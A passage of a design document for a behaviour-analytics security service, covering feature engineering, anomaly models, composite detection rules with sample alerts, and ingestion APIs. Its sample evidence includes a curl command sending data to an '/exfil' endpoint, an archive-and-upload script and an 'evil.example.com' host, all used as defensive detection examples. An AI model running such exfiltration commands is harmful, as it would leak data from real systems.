# 04 — Multi-Modal UEBA (User & Entity Behavior Analytics)

- **Impact:** ★★★ (Critical — surfaces unknown threats via behavioral baselines)
- **Effort:** 4/5
- **Risk:** 🟡 Medium (model accuracy tuning, cold-start profiling, real-time inference latency)
- **New microservice:** `backend/ueba-service/`
- **Depends on:** Redis (streams + state), PostgreSQL (event store), NumPy/SciPy/Scikit-learn (models), clickhouse (optional — long-term event archive)

---

## 1. Overview

The **Multi-Modal UEBA engine** ingests event streams across four behavioral axes (auth, network, data access, process execution), computes per-user/per-entity feature vectors on a sliding hourly window, runs four anomaly detection models (Z-score, Isolation Forest, LOF, ensemble weighted vote), and produces interpretable anomaly alerts.

Unlike traditional rule-based SIEM, UEBA establishes a **dynamic baseline** for every entity and flags deviations that would be impossible to encode as static signatures: a finance user suddenly accessing S3 at 3 AM, an SSH session from an unrecognised geo-location, a workstation beaconing to 50 unique external IPs per minute, or a developer escalating privileges via a suspicious process tree.

### 1.1 Key Design Goals

- **Four-axis coverage** — Model auth, network, data, and process behaviors independently before fusing into a holistic risk score.
- **Multi-model voting** — No single algorithm dominates. Z-score is fast, Isolation Forest handles non-linear separations, LOF detects local outliers, and an ensemble layer weights them by axis-specific precision history.
- **Cold-start handling** — New users/entities get population-level baselines for the first 24 hours before per-entity profiles converge.
- **Streaming inference** — Feature vectors are computed and scored in sub-second time via Redis streams; batch jobs are only used for model retraining (hourly).
- **Actionable output** — Every alert includes per-feature anomaly contribution, evidence events, and human-readable reasoning.

### 1.2 Scope

| Scope | Description |
|---|---|
| **In scope** | Auth event ingestion, network flow ingestion, data access event ingestion, process event ingestion, feature engineering pipeline, Z-score/IF/LOF/ensemble model layer, Redis alert output, user score API, alert API, timeline API, cold-start baseline logic, hourly retraining scheduler. |
| **Out of scope** | Long-term ( > 90 day) event archival (handled by Clickhouse sink), SIEM connector logic, incident creation (consumed by downstream). |

### 1.3 Dependencies

| Dependency | Purpose |
|---|---|
| **Redis Streams** | Ingestion buffer + ordered event storage for windowed feature computation. |
| **PostgreSQL** | Event store (relational), user scores, alert records. |
| **NumPy / SciPy** | Statistical computations (Z-score, percentile rank, FFT for beaconing detection). |
| **Scikit-learn** | Isolation Forest and LOF model training + inference. |
| **APScheduler** | In-process scheduler for hourly retraining + cold-start promotion. |
| **Pydantic** | Request/response schema validation and settings management. |

---

## 2. Architecture

```
┌─────────────────────────────────────────────────────────────────────────────────────────────┐
│                              DATA SOURCE LAYER                                               │
│                                                                                              │
│  ┌──────────────────┐  ┌──────────────────┐  ┌──────────────────┐  ┌──────────────────────┐ │
│  │   Auth Events    │  │  Network Events  │  │  Data Access     │  │   Process Events     │ │
│  │                  │  │                  │  │                  │  │                      │ │
│  │ • login/logout   │  │ • flow logs      │  │ • S3 GetObject   │  │ • fork/exec          │ │
│  │ • MFA attempts   │  │ • DNS queries    │  │ • DB queries     │  │ • process create     │ │
│  │ • password       │  │ • TLS handshakes │  │ • file reads     │  │ • process terminate  │ │
│  │   changes        │  │ • conn durations │  │ • API calls      │  │ • module load        │ │
│  │ • token refresh  │  │                  │  │                  │  │ • thread create      │ │
│  └────────┬─────────┘  └────────┬─────────┘  └────────┬─────────┘  └──────────┬───────────┘ │
│           │                     │                     │                        │             │
│           │  POST /api/ueba    │  POST /api/ueba    │  POST /api/ueba       │  POST       │
│           │  /ingest/auth      │  /ingest/network   │  /ingest/data        │  /api/ueba  │
│           │                     │                     │                        │  /ingest/   │
│           ▼                     ▼                     ▼                        ▼  process    │
└─────────────────────────────────────────────────────────────────────────────────────────────┘

┌─────────────────────────────────────────────────────────────────────────────────────────────┐
│                              INGESTION LAYER  (ueba-service)                                  │
│                                                                                              │
│  ┌──────────────────────────────────────────────────────────────────────────────────────┐   │
│  │                           Redis Streams (4 shards)                                      │   │
│  │                                                                                        │   │
│  │  stream:ueba:auth    stream:ueba:network    stream:ueba:data    stream:ueba:proc      │   │
│  │  [event]─────▶[]    [event]─────▶[]        [event]─────▶[]    [event]─────▶[]        │   │
│  └───────────────────────────────────┬────────────────────────────────────────────────────┘   │
│                                      │                                                        │
│                                      ▼                                                        │
│  ┌──────────────────────────────────────────────────────────────────────────────────────┐   │
│  │                        Event Consumer Workers (4 goroutines)                            │   │
│  │                                                                                        │   │
│  │  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐               │   │
│  │  │ auth worker  │  │ net worker   │  │ data worker  │  │ proc worker  │               │   │
│  │  │              │  │              │  │              │  │              │               │   │
│  │  │ validate     │  │ validate     │  │ validate     │  │ validate     │               │   │
│  │  │ enrich geo   │  │ enrich geo   │  │ enrich tags  │  │ enrich tree  │               │   │
│  │  │ write PG     │  │ write PG     │  │ write PG     │  │ write PG     │               │   │
│  │  └──────┬───────┘  └──────┬───────┘  └──────┬───────┘  └──────┬───────┘               │   │
│  │         │                 │                 │                 │                        │   │
│  │         ▼                 ▼                 ▼                 ▼                        │   │
│  └──────────────────────────────────────────────────────────────────────────────────────┘   │
└─────────────────────────────────────────────────────────────────────────────────────────────┘

                                        │
                                        ▼
┌─────────────────────────────────────────────────────────────────────────────────────────────┐
│                              FEATURE ENGINEERING LAYER                                        │
│                                                                                              │
│  ┌──────────────────────────────────────────────────────────────────────────────────────┐   │
│  │                     Sliding Window Aggregator (Redis + PG)                              │   │
│  │                                                                                        │   │
│  │  For each (entity_id, axis) pair, maintain a time-ordered list of events within the     │   │
│  │  last T hours (configurable per axis, default 1h for auth/net, 24h for data/proc).      │   │
│  │                                                                                        │   │
│  │  Window is advanced on every new event: O(1) append to Redis sorted set, O(n) trim.    │   │
│  └───────────────────────────────────┬────────────────────────────────────────────────────┘   │
│                                      │                                                        │
│                                      ▼                                                        │
│  ┌──────────────────────────────────────────────────────────────────────────────────────┐   │
│  │                        Feature Vector Builder                                           │   │
│  │                                                                                        │   │
│  │  For each axis, produce a fixed-length float vector:                                    │   │
│  │    ┌────────────────────────────────────────────────────────────┐                      │   │
│  │    │ auth_vector:  [login_rate, fail_rate, geo_entropy,         │                      │   │
│  │    │                hour_entropy, mfa_fail_rate, tty_rate, ...] │                      │   │
│  │    │ net_vector:   [conn_rate, unique_dst_rate, bytes_avg,      │                      │   │
│  │    │                dns_entropy, tls_fail_rate, port_entropy]   │                      │   │
│  │    │ data_vector:  [read_rate, write_rate, volume_bytes,        │                      │   │
│  │    │                obj_count, sensitive_ratio, api_count]      │                      │   │
│  │    │ proc_vector:  [exec_rate, unique_bin_rate, child_avg,      │                      │   │
│  │    │                tree_depth_avg, dll_load_rate, total_children]                    │   │
│  │    └────────────────────────────────────────────────────────────┘                      │   │
│  │                                                                                        │   │
│  │  Feature vectors are cached in Redis (key: ueba:features:{entity_id}:{axis})            │   │
│  │  with a 60-second TTL to avoid recomputation on every model evaluation.                 │   │
│  └───────────────────────────────────┬────────────────────────────────────────────────────┘   │
└─────────────────────────────────────────────────────────────────────────────────────────────┘

                                        │
                                        ▼
┌─────────────────────────────────────────────────────────────────────────────────────────────┐
│                              MODEL LAYER                                                      │
│                                                                                              │
│  ┌──────────────────────────────────────────────────────────────────────────────────────┐   │
│  │                               Model Registry                                            │   │
│  │                                                                                        │   │
│  │  ┌──────────────┐  ┌──────────────────┐  ┌──────────────┐  ┌────────────────────┐     │   │
│  │  │   Z-score    │  │  Isolation Forest │  │     LOF      │  │    Ensemble        │     │   │
│  │  │              │  │                  │  │              │  │    Weighted Vote    │     │   │
│  │  │ per-feature  │  │ non-linear       │  │ local         │  │                    │     │   │
│  │  │ std-dev      │  │ separation       │  │ density       │  │ fuses 3 scores     │     │   │
│  │  │ distance     │  │ anomaly score    │  │ outlier       │  │ per axis into      │     │   │
│  │  │              │  │                  │  │ detection     │  │ final risk[0-1]    │     │   │
│  │  │ threshold:   │  │ contamination:   │  │ n_neighbors:  │  │                    │     │   │
│  │  │  |Z| > 3.0   │  │ 0.05 (auto)     │  │ 20            │  │ weights learned    │     │   │
│  │  │              │  │                  │  │              │  │ from precision     │     │   │
│  │  │ cold-start:  │  │ retrain: hourly │  │ retrain:     │  │ per-(axis, model)   │     │   │
│  │  │ population μ │  │ per axis         │  │ hourly       │  │                    │     │   │
│  │  │ and σ        │  │                  │  │              │  │                    │     │   │
│  │  └──────┬───────┘  └────────┬─────────┘  └──────┬───────┘  └─────────┬──────────┘     │   │
│  │         │                   │                    │                     │                │   │
│  │         ▼                   ▼                    ▼                     ▼                │   │
│  │  ┌──────────────────────────────────────────────────────────────────────────────────┐   │   │
│  │  │                        Anomaly Score Fuser                                          │   │   │
│  │  │                                                                                    │   │   │
│  │  │  For each (entity_id, axis):                                                        │   │   │
│  │  │    z_raw = ZScoreModel.predict(feature_vector)     → z_score ∈ [0, 1]               │   │   │
│  │  │    if_raw = IFModel.predict(feature_vector)         → if_score ∈ [0, 1]              │   │   │
│  │  │    lof_raw = LOFModel.predict(feature_vector)       → lof_score ∈ [0, 1]             │   │   │
│  │  │    axis_risk = fusion(z_score, if_score, lof_score)  → [0, 1]                       │   │   │
│  │  │                                                                                    │   │   │
│  │  │  Then fuse across axes for holistic entity risk:                                   │   │   │
│  │  │    entity_risk = 1 - ∏_{axis}(1 - axis_risk)                                       │   │   │
│  │  │                                                                                    │   │   │
│  │  └──────────────────────────────────────────────────────────────────────────────────┘   │   │
│  └──────────────────────────────────────────────────────────────────────────────────────┘   │
└─────────────────────────────────────────────────────────────────────────────────────────────┘

                                        │
                                        ▼
┌─────────────────────────────────────────────────────────────────────────────────────────────┐
│                              ALERT LAYER                                                      │
│                                                                                              │
│  ┌──────────────────────────────────────────────────────────────────────────────────────┐   │
│  │                        Alert Generator                                                   │   │
│  │                                                                                        │   │
│  │  When entity_risk > threshold (default 0.7):                                            │   │
│  │    1. Determine root-cause axis (max axis_risk)                                          │   │
│  │    2. Find top-3 contributing features (|Z-scores|)                                     │   │
│  │    3. Gather evidence events from window                                                 │   │
│  │    4. Write to ueba_alerts (PG)                                                         │   │
│  │    5. Publish to Redis channel ueba:alerts (for downstream consumers)                   │   │
│  │    6. Update user_scores (PG) with latest scores                                        │   │
│  │                                                                                        │   │
│  └──────────────────────────────────────────────────────────────────────────────────────┘   │
│                                                                                              │
│                                      │                                                       │
│                                      ▼                                                       │
│  ┌──────────────────────────────────────────────────────────────────────────────────────┐   │
│  │                            Redis Alerts Stream                                          │   │
│  │                                                                                        │   │
│  │  channel: ueba:alerts                                                                  │   │
│  │  ┌────────────────────────────────────────────────────────────────────────────────┐    │   │
│  │  │ { "alert_id": "ueba-...", "entity_id": "usr_jdoe", "entity_type": "user",     │    │   │
│  │  │   "axis_risks": {"auth": 0.92, "net": 0.45, "data": 0.12, "proc": 0.01},     │    │   │
│  │  │   "entity_risk": 0.92, "top_features": [...], "evidence": [...],             │    │   │
│  │  │   "timestamp": "..." }                                                        │    │   │
│  │  └────────────────────────────────────────────────────────────────────────────────┘    │   │
│  │                                                                                        │   │
│  │  Downstream consumers: siem-app (incident creation), alert-manager (notification)       │   │
│  └──────────────────────────────────────────────────────────────────────────────────────┘   │
└─────────────────────────────────────────────────────────────────────────────────────────────┘
```

### 2.1 Component Responsibilities

| Component | Role |
|---|---|
| **Ingestion API** | Four REST endpoints that validate, enrich, and write incoming events to PostgreSQL + Redis Streams. Each axis has a dedicated handler for schema-validated ingestion. |
| **Redis Streams** | Ordered, replayable event log per axis. Workers consume from these streams to decouple ingestion from feature computation. |
| **Event Consumer Workers** | Long-lived processes that read from Redis streams, perform enrichment (geo-IP, host tagging, process ancestry), and materialize the sliding-window event buffer. |
| **Sliding Window Aggregator** | Maintains time-ordered per-entity event lists per axis. Trims events older than the window duration. Produces raw counts and sets for feature computation. |
| **Feature Vector Builder** | Reads the window buffer and computes the fixed-length feature vector for each axis. Results are cached in Redis for 60 s. |
| **Model Registry** | Holds trained Z-score params (μ, σ per feature), serialized Isolation Forest and LOF models (pickle), and the ensemble weight matrix. Models are reloaded hourly after retraining. |
| **Anomaly Score Fuser** | Runs all four models on the feature vector, normalizes outputs to [0, 1], fuses per axis, then fuses axes. |
| **Alert Generator** | Threshold-gated alert producer. Computes contributing features, gathers evidence, writes to PostgreSQL and publishes to Redis. |
| **Retraining Scheduler** | Runs hourly: gathers labeled and unlabeled event windows for each axis, retrains IF/LOF models, recomputes Z-score population statistics, updates the ensemble weight matrix. |

### 2.2 Technology Choices

| Decision | Rationale |
|---|---|
| **Python** for the microservice | Dominant ML ecosystem (scikit-learn, numpy, scipy), broadest library support for stat/ML pipelines. |
| **Redis Streams** over Kafka | Lower operational overhead for a single-service pipeline; built-in consumer group semantics; ease of trimming to window size. |
| **Separate per-axis models** vs one unified model | Each axis has fundamentally different feature distributions and event rates. Independent models allow axis-specific threshold tuning, retraining cadence, and cold-start handling. |
| **Z-score + IF + LOF** | Z-score is interpretable and fast (O(n) features). IF handles high-dimensional non-linear patterns. LOF catches local outliers that IF can miss. Ensemble fusion smooths weaknesses. |
| **Pickle for model serialization** | Standard scikit-learn serialization. Models are small (<1 MB per axis) and reloaded on scheduler tick. |

---

## 3. Feature Engineering

Each axis produces a fixed-length feature vector per (entity_type, entity_id) per window. Features are computed from the sliding window buffer.

### 3.1 Auth Axis

Window: default `T = 1 hour`, sliding by event arrival.

```
auth_vector = [
  login_rate,           // total logins / T (in hours, fractional)
  fail_rate,            // failed logins / T
  fail_ratio,           // failed / (failed + successful), NaN-safe → 0.0
  unique_source_ips,    // count distinct source IPs
  unique_geo_cities,    // count distinct geo-city from IP
  unique_auth_methods,  // count distinct auth methods (password, MFA, cert, SSO)
  hour_entropy,         // Shannon entropy of event distribution across 24 hour-buckets
  mfa_fail_rate,        // MFA failures / total MFA attempts
  tty_rate,             // interactive/TTY logins / total logins
  service_account_ratio,// service-account logins / total logins
  geo_velocity_kmh,     // max geographic speed (km) between consecutive logins / Δt hours
                        //   uses haversine distance between geo coords of source IPs
  off_hours_ratio,      // logins outside 08:00-18:00 local / total logins
]
```

**Formulas:**

- **hour_entropy**: `H = -∑_{h=0}^{23} p(h) · log₂(p(h))` where `p(h) = countₕ / total`
- **fail_ratio**: `r = failed / (failed + successful)`, clipped to `[0, 1]`
- **geo_velocity_kmh**: `v = max_{i}(haversine(locᵢ, locᵢ₊₁) / Δtᵢ)` in km/h. Set to 0 if fewer than 2 geo-tagged events.
- **off_hours_ratio**: `o = count(t ∉ [8, 18]) / total`

### 3.2 Network Axis

Window: default `T = 1 hour`.

```
net_vector = [
  conn_rate,            // total outbound connections / T
  unique_dst_ips,       // count distinct destination IPs
  unique_dst_ports,     // count distinct destination ports
  unique_protocols,     // count distinct L4 protocols
  bytes_total,          // sum of bytes in/out
  bytes_avg,            // mean bytes per connection
  bytes_std,            // std-dev of bytes per connection
  duration_avg,         // mean connection duration (seconds)
  duration_std,         // std-dev of connection duration
  dns_entropy,          // Shannon entropy of queried domain name lengths
                        //   (indicator of DGA/randomised domains)
  dns_nxdomain_rate,    // NXDOMAIN responses / total DNS queries
  tls_fail_rate,        // TLS handshake failures / total TLS attempts
  beacon_regularity,    // FFT-based periodicity score ∈ [0, 1]
                        //   (see Section 4.4 for algorithm)
  port_entropy,         // Shannon entropy of destination port distribution
  country_entropy,      // Shannon entropy of destination IP geo-countries
  new_dst_ratio,        // dst IPs never seen before / unique_dst_ips
                        //   "never seen" uses a 7-day bloom filter in Redis
  conn_rate_std,        // std-dev of connections across 5-min sub-buckets
]
```

**Beacon regularity (FFT method):**

```
BEACON_REGULARITY(x):
  Input: timestamps t[0..N-1] of outbound connections in window
  1. Compute inter-arrival times d[i] = t[i+1] - t[i] for i = 0..N-2
  2. If len(d) < 8, return 0.0 (insufficient data)
  3. Apply Hann window to d
  4. Compute FFT of length nextpow2(len(d))
  5. Find max magnitude bin (excluding DC)
  6. normalised_magnitude = max_mag / mean(|d|)
  7. score = sigmoid(normalised_magnitude - 2.0, k=2.0)
  8. Return score ∈ [0, 1]
```

### 3.3 Data Access Axis

Window: default `T = 24 hours` (longer window because data access patterns are coarser).

```
data_vector = [
  read_rate,            // total read operations (S3 GET, DB SELECT, file read) / T
  write_rate,           // total write operations (S3 PUT, DB INSERT/UPDATE, file write) / T
  delete_rate,          // total delete operations / T
  volume_bytes_read,    // total bytes / T (read direction)
  volume_bytes_written, // total bytes / T (write direction)
  obj_count,            // count of unique objects/files accessed
  sensitive_ratio,      // accesses to tagged "sensitive" data / total accesses
                        //   sensitivity tags from data catalog
  api_rate,             // total API calls / T
  unique_services,      // count distinct services (S3, RDS, SQS, etc.)
  off_hours_ratio,      // accesses outside business hours / total
  new_obj_ratio,        // objects never accessed before / obj_count
                        //   "never accessed" uses a 14-day set in Redis
  volume_avg_per_obj,   // mean bytes per object accessed
  volume_std_per_obj,   // std-dev of bytes per object
  access_hour_entropy,  // Shannon entropy of hourly distribution
  user_agent_entropy,   // Shannon entropy of user-agent / client strings
]
```

### 3.4 Process Axis

Window: default `T = 24 hours`.

```
proc_vector = [
  exec_rate,            // total process creates / T
  unique_bin_rate,      // count distinct binary paths
  child_avg,            // mean children per parent process
  child_std,            // std-dev of children per parent
  tree_depth_avg,       // mean process tree depth
  tree_depth_max,       // maximum process tree depth
  dll_load_rate,        // total DLL/library loads / T
  unique_dll_rate,      // count distinct DLL paths loaded
  script_interp_ratio,  // script interpreter invocations (python, bash, powershell, etc.) / total
  unsigned_bin_ratio,   // unsigned binary executions / total
  suspicious_parent_ratio,  // processes with "suspicious" parent-child relationship
                            //   e.g., word.exe → powershell.exe, browser.exe → cmd.exe
  rare_bin_score,       // proportion of binaries seen fewer than 3 times across all entities
                        //   (global rarity dashboard)
  proc_spawn_rate_std,  // std-dev of exec rate across 5-min sub-buckets
  cmdline_entropy,      // Shannon entropy of command-line argument characters
                        //   high entropy indicates obfuscated/encoded commands
]
```

---

## 4. Detection Rules

The UEBA engine has no static rules — all detection is through the model layer. However, the following **composite rules** combine model signals with feature-level heuristics to produce high-precision alerts. Each rule runs **after** the model has scored a window.

### 4.1 Impossible Travel (Auth + Geo Velocity)

**Trigger:** `auth_axis_risk > 0.6 AND geo_velocity_kmh > 800.0`

**Rationale:** Even a private jet cannot exceed ~900 km/h. Any inter-login speed > 800 km/h (commercial flight speed) implies credential misuse.

**Severity formula:**

```
severity = clamp(
  (geo_velocity_kmh / 2000.0) * 3.0 + auth_axis_risk * 2.0,
  1.0, 10.0
)
```

Where:
- `clamp(x, lo, hi)`: clips value to `[lo, hi]`
- Severity 1–3 = LOW, 4–6 = MEDIUM, 7–8 = HIGH, 9–10 = CRITICAL

**Evidence output:**
```json
{
  "alert_id": "ueba-<ulid>",
  "rule": "impossible_travel",
  "entity_id": "usr_jdoe",
  "entity_type": "user",
  "severity": 8.7,
  "severity_label": "high",
  "axis": "auth",
  "contributing_features": [
    {"feature": "geo_velocity_kmh", "value": 1423.0, "z_score": 6.2},
    {"feature": "auth_axis_risk",   "value": 0.88,   "z_score": 3.4}
  ],
  "evidence": [
    {"event_id": "auth-001", "timestamp": "2026-05-22T08:00:00Z",
     "type": "login", "source_ip": "10.0.1.10", "geo": "New York, US"},
    {"event_id": "auth-002", "timestamp": "2026-05-22T08:05:00Z",
     "type": "login", "source_ip": "203.0.113.5", "geo": "Moscow, RU"}
  ],
  "entity_risk_score": 0.92,
  "timestamp": "2026-05-22T08:05:01Z"
}
```

### 4.2 Data Hoarding (Data + Process)

**Trigger:** `data_axis_risk > 0.55 AND data_vector.volume_bytes_read > 1 GB AND proc_vector.script_interp_ratio > 0.3`

**Rationale:** A user reading large volumes of data while running script interpreters suggests automated data staging (exfiltration prep).

**Severity formula:**

```
vol_factor = log10(data_vector.volume_bytes_read / 1e9)   // 0 at 1 GB, ~1 at 10 GB, ~2 at 100 GB
script_factor = min(proc_vector.script_interp_ratio * 2.0, 2.0)
severity = clamp(vol_factor * 2.5 + script_factor * 2.0 + data_axis_risk * 2.0, 1.0, 10.0)
```

**Evidence output:**
```json
{
  "alert_id": "ueba-<ulid>",
  "rule": "data_hoarding",
  "entity_id": "usr_smith",
  "entity_type": "user",
  "severity": 7.2,
  "severity_label": "high",
  "axis": "data",
  "contributing_features": [
    {"feature": "volume_bytes_read",  "value": 4.7e9, "z_score": 5.1},
    {"feature": "script_interp_ratio","value": 0.42,  "z_score": 3.8},
    {"feature": "data_axis_risk",     "value": 0.71,  "z_score": 2.9}
  ],
  "evidence": [
    {"event_id": "data-089", "timestamp": "2026-05-22T09:15:00Z",
     "type": "s3:GetObject", "resource": "s3://hr-data/payroll/2026-Q2.csv", "bytes": 2048000000},
    {"event_id": "data-091", "timestamp": "2026-05-22T09:17:00Z",
     "type": "s3:GetObject", "resource": "s3://hr-data/pii/employees.json", "bytes": 1500000000},
    {"event_id": "proc-022", "timestamp": "2026-05-22T09:18:00Z",
     "type": "process:create", "binary": "/usr/bin/python3",
     "cmdline": "python3 /tmp/archive_and_upload.py"}
  ],
  "entity_risk_score": 0.85,
  "timestamp": "2026-05-22T09:18:01Z"
}
```

### 4.3 Privilege Escalation via Process Tree (Process)

**Trigger:** `proc_axis_risk > 0.65 AND proc_vector.suspicious_parent_ratio > 0.4 AND proc_vector.tree_depth_avg > 3.0`

**Rationale:** Deep process trees with suspicious parent-child pairs (e.g., word.exe spawning powershell.exe which spawns net.exe) are classic privilege escalation / lateral movement patterns.

**Severity formula:**

```
tree_factor = min(proc_vector.tree_depth_avg / 10.0, 2.0)
susp_factor = proc_vector.suspicious_parent_ratio * 3.0
severity = clamp(tree_factor * 3.0 + susp_factor * 2.5 + proc_axis_risk * 2.0, 1.0, 10.0)
```

**Evidence output:**
```json
{
  "alert_id": "ueba-<ulid>",
  "rule": "privilege_escalation_process_tree",
  "entity_id": "srv-db-01",
  "entity_type": "host",
  "severity": 9.1,
  "severity_label": "critical",
  "axis": "proc",
  "contributing_features": [
    {"feature": "tree_depth_avg",          "value": 5.7,  "z_score": 4.3},
    {"feature": "suspicious_parent_ratio",  "value": 0.62, "z_score": 5.8},
    {"feature": "proc_axis_risk",           "value": 0.89, "z_score": 3.9}
  ],
  "evidence": [
    {"event_id": "proc-031", "timestamp": "2026-05-22T10:00:00Z",
     "type": "process:create", "binary": "/usr/sbin/sshd",
     "parent": "systemd", "child": "/usr/bin/bash", "uid": 0},
    {"event_id": "proc-032", "timestamp": "2026-05-22T10:00:01Z",
     "type": "process:create", "binary": "/usr/bin/bash",
     "parent": "sshd", "child": "/usr/bin/sudo", "uid": 1001},
    {"event_id": "proc-033", "timestamp": "2026-05-22T10:00:02Z",
     "type": "process:create", "binary": "/usr/bin/sudo",
     "parent": "bash", "child": "/usr/bin/python3", "uid": 1001},
    {"event_id": "proc-034", "timestamp": "2026-05-22T10:00:03Z",
     "type": "process:create", "binary": "/usr/bin/python3",
     "parent": "sudo", "child": "/usr/bin/nmap", "uid": 0}
  ],
  "entity_risk_score": 0.95,
  "timestamp": "2026-05-22T10:00:04Z"
}
```

### 4.4 C2 Beaconing (Network + FFT)

**Trigger:** `net_axis_risk > 0.5 AND net_vector.beacon_regularity > 0.75 AND net_vector.unique_dst_ips < 5`

**Rationale:** High FFT regularity score with a small set of destinations is the textbook beaconing signature — a compromised host phoning home to a C2 server at regular intervals.

**Severity formula:**

```
regularity_factor = net_vector.beacon_regularity * 5.0
dst_factor = max(0.0, 1.0 - net_vector.unique_dst_ips / 5.0) * 3.0
severity = clamp(regularity_factor + dst_factor + net_axis_risk * 3.0, 1.0, 10.0)
```

**Evidence output:**
```json
{
  "alert_id": "ueba-<ulid>",
  "rule": "c2_beaconing",
  "entity_id": "srv-web-01",
  "entity_type": "host",
  "severity": 9.5,
  "severity_label": "critical",
  "axis": "net",
  "contributing_features": [
    {"feature": "beacon_regularity",  "value": 0.94, "z_score": 7.2},
    {"feature": "unique_dst_ips",    "value": 2,     "z_score": -2.8},
    {"feature": "conn_rate_std",     "value": 0.3,   "z_score": 3.1},
    {"feature": "net_axis_risk",     "value": 0.94,  "z_score": 5.5}
  ],
  "evidence": [
    {"event_id": "net-145", "timestamp": "2026-05-22T11:00:00Z",
     "type": "connection", "src_ip": "10.0.1.50", "dst_ip": "198.51.100.22",
     "dst_port": 443, "bytes": 4096},
    {"event_id": "net-146", "timestamp": "2026-05-22T11:01:00Z",
     "type": "connection", "src_ip": "10.0.1.50", "dst_ip": "198.51.100.22",
     "dst_port": 443, "bytes": 4096},
    {"event_id": "net-147", "timestamp": "2026-05-22T11:02:00Z",
     "type": "connection", "src_ip": "10.0.1.50", "dst_ip": "198.51.100.22",
     "dst_port": 443, "bytes": 4096},
    {"event_id": "net-148", "timestamp": "2026-05-22T11:03:00Z",
     "type": "connection", "src_ip": "10.0.1.50", "dst_ip": "203.0.113.5",
     "dst_port": 8443, "bytes": 512}
  ],
  "entity_risk_score": 0.97,
  "timestamp": "2026-05-22T11:03:01Z"
}
```

### 4.5 Cross-Axis Anomaly Fusion (Ensemble catch-all)

**Trigger:** `entity_risk > 0.8 AND no single axis_risk > 0.7`

**Rationale:** When no individual axis screams "anomaly!" but the fused entity risk is high, this indicates a subtle multi-vector attack — e.g., a slight increase in off-hours auth + slight increase in data reads + unusual process. The ensemble catches distributed attacks that single-axis rules miss.

**Severity formula:**

```
severity = clamp(entity_risk * 8.0 + 1.0, 1.0, 10.0)
```

**Evidence output:**
```json
{
  "alert_id": "ueba-<ulid>",
  "rule": "cross_axis_anomaly_fusion",
  "entity_id": "usr_ajones",
  "entity_type": "user",
  "severity": 6.8,
  "severity_label": "medium",
  "axis": "fusion",
  "contributing_features": [
    {"feature": "entity_risk",           "value": 0.83, "z_score": null},
    {"feature": "auth_axis_risk",         "value": 0.48, "z_score": 2.1},
    {"feature": "net_axis_risk",          "value": 0.31, "z_score": 1.5},
    {"feature": "data_axis_risk",        "value": 0.44, "z_score": 2.0},
    {"feature": "proc_axis_risk",         "value": 0.35, "z_score": 1.8}
  ],
  "evidence": [
    {"event_id": "auth-052", "timestamp": "2026-05-22T12:00:00Z",
     "type": "login", "note": "off-hours login (02:00 local)"},
    {"event_id": "data-112", "timestamp": "2026-05-22T12:05:00Z",
     "type": "s3:GetObject", "resource": "s3://finance/reports/Q3-2025.xlsx"},
    {"event_id": "proc-078", "timestamp": "2026-05-22T12:10:00Z",
     "type": "process:create", "binary": "/usr/bin/curl",
     "cmdline": "curl -s http://198.51.100.22:8080/exfil"}
  ],
  "entity_risk_score": 0.83,
  "timestamp": "2026-05-22T12:10:02Z"
}
```

---

## 5. API Contracts

All endpoints are prefixed with `/api/ueba` and return `Content-Type: application/json`.

### 5.1 `POST /api/ueba/ingest/auth`

Ingest an authentication event.

**Request:**
```json
{
  "event_id": "auth-001",
  "entity_id": "usr_jdoe",
  "entity_type": "user",
  "timestamp": "2026-05-22T08:00:00Z",
  "event_type": "login",
  "success": true,
  "source_ip": "10.0.1.10",
  "source_geo": {
    "city": "New York",
    "country": "US",
    "lat": 40.7128,
    "lon": -74.0060
  },
  "auth_method": "password",
  "user_agent": "Mozilla/5.0 ...",
  "target_resource": "sso.internal",
  "hostname": "corp-laptop-42",
  "service_account": false,
  "session_id": "sess_a1b2c3"
}
```

| Field | Type | Required | Description |
|---|---|---|---|
| `event_id` | string | Y | Unique event identifier. |
| `entity_id` | string | Y | User ID or host ID for the entity. |
| `entity_type` | string | Y | `user` or `host`. |
| `timestamp` | string (ISO8601) | Y | Event timestamp. |
| `event_type` | string | Y | `login`, `logout`, `mfa_challenge`, `password_change`, `token_refresh`, `mfa_failure`, `login_failure`. |
| `success` | boolean | Y | Whether the operation succeeded. |
| `source_ip` | string | Y | Originating IP address. |
| `source_geo` | object | N | Geo-location of source IP. |
| `auth_method` | string | N | `password`, `mfa`, `certificate`, `sso`, `api_token`, `kerberos`. |
| `user_agent` | string | N | Client user-agent string. |
| `target_resource` | string | N | Target service or application. |
| `hostname` | string | N | Hostname of the device used. |
| `service_account` | boolean | N | Whether the account is a service account. |
| `session_id` | string | N | Session identifier for correlation. |

**Response `202 Accepted`:**
```json
{
  "status": "accepted",
  "event_id": "auth-001",
  "queued": true,
  "estimated_latency_ms": 150
}
```

### 5.2 `POST /api/ueba/ingest/network`

Ingest a network connection event.

**Request:**
```json
{
  "event_id": "net-145",
  "entity_id": "srv-web-01",
  "entity_type": "host",
  "timestamp": "2026-05-22T11:00:00Z",
  "src_ip": "10.0.1.50",
  "dst_ip": "198.51.100.22",
  "dst_port": 443,
  "protocol": "TCP",
  "bytes_sent": 2048,
  "bytes_received": 2048,
  "duration_ms": 450,
  "tls": {
    "version": "TLSv1.3",
    "sni": "evil.example.com",
    "success": true
  },
  "dns_query": null,
  "process_id": "proc-145",
  "user_id": "usr_jdoe"
}
```

| Field | Type | Required | Description |
|---|---|---|---|
| `event_id` | string | Y | Unique event identifier. |
| `entity_id` | string | Y | Host ID making the connection. |
| `entity_type` | string | Y | `host`. |
| `timestamp` | string (ISO8601) | Y | Event timestamp. |
| `src_ip` | string | Y | Source IP. |
| `dst_ip` | string | Y | Destination IP. |
| `dst_port` | integer | Y | Destination port (0–65535). |
| `protocol` | string | Y | `TCP`, `UDP`, `ICMP`. |
| `bytes_sent` | integer | N | Bytes sent (0 if unknown). |
| `bytes_received` | integer | N | Bytes received (0 if unknown). |
| `duration_ms` | integer | N | Connection duration in milliseconds. |
| `tls` | object | N | TLS handshake details. |
| `tls.version` | string | N | TLS version. |
| `tls.sni` | string | N | TLS Server Name Indication. |
| `tls.success` | boolean | N | Whether handshake succeeded. |
| `dns_query` | string | N | DNS query name if this is a DNS event. |
| `process_id` | string | N | Correlating process event ID. |
| `user_id` | string | N | User ID associated with the connection. |

**Response `202 Accepted`:**
```json
{
  "status": "accepted",
  "event_id": "net-145",
  "queued": true
}
```

### 5.3 `POST /api/ueba/ingest/data`

Ingest a data access event.

**Request:**
```json
{
  "event_id": "data-089",
  "entity_id": "usr_smith",
